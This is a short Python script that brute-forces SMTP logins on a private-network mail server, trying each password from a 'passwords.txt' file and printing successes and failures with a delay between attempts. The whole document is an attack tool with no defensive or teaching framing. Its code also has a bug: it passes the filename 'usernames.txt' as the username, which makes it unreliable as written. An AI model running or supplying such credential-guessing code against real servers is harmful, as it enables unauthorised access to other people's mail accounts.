import smtplib
import time

smtp_server = '192.168.1.2'
smtp_port = 25
username = 'usernames.txt'
passwords_file = 'passwords.txt' 


def brute_force():
   
    with open(passwords_file, 'r') as f:
        passwords = f.read().splitlines()

    for password in passwords:
        try:
           
            server = smtplib.SMTP(smtp_server, smtp_port)
            server.login(username, password)
            print(f"Login successful with password: {password}")
            server.quit()
            return
        except smtplib.SMTPAuthenticationError:
            print(f"Login failed with password: {password}")
        except smtplib.SMTPServerDisconnected as e:
            print(f"Connection reset by server: {e}")
            break
        except Exception as e:
            print(f"An error occurred: {e}")
        finally:
            try:
                server.quit()
            except:
                pass

        
        time.sleep(2)


if __name__ == '__main__':
    brute_force()
